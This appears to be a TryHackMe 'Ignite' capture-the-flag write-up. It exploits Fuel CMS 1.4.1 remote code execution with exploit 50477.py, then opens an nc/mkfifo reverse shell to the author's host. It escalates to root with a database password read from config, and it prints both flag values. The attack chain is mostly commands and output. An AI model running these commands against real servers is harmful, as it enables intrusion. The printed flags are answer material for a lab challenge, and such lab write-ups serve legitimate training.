TryHackMe - Ignite
Target
IP: 10.112.160.160
Room: Ignite
What I Found
Website running Fuel CMS 1.4.1
Vulnerable to Remote Code Execution (RCE)
Exploitation
Used exploit 50477.py for Fuel CMS 1.4.1:

python3 50477.py -u http://10.112.160.160
Got command execution as www-data: 

Enter Command $ whoami
www-data

Enter Command $ pwd
/var/www/html

Enter Command $ cat /home/*/flag.txt
6470e394cbf6dab6a91682cc8585059b 


Enter Command $ ls -la
fuel
index.php
...
Reverse Shell
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <my ip> 1234 >/tmp/fsystem 

nc -lvnp 1234

www-data@ubuntu:/var/www/html/fuel/application/config$ ls -a
.                    config.php         google.php     redirects.php
..                   constants.php      hooks.php      routes.php
MY_config.php        custom_fields.php  index.html     smileys.php
MY_fuel.php          database.php   

www-data@ubuntu:/var/www/html/fuel/application/config$ cat  database.php
   $db['default'] = array(
        'dsn'   => '',
        'hostname' => 'localhost',
        'username' => 'root',
        'password' => 'mememe',
        'database' => 'fuel_schema',
        'dbdriver' => 'mysqli',
        'dbprefix' => '',
        'pconnect' => FALSE,
        'db_debug' => (ENVIRONMENT !== 'production'),
        'cache_on' => FALSE,

after found passwod <root>
Now i will be root 
www-data@ubuntu:/var/www/html/fuel/application/config$  su root
password : mememe

root@ubuntu:/var/www/html/fuel/application/config$ whoami
whoami
root

root@ubuntu:~# cat root.txt
cat root.txt
b9bbcb33e11b80be759c4e844862482d 


Proof
Got www-data shell
Working directory: /var/www/html
Listed Fuel CMS files
Risk
Attacker can execute commands on the server as www-data and get a reverse shell, then try privilege escalation to root.

Fix
Update Fuel CMS to a patched version.

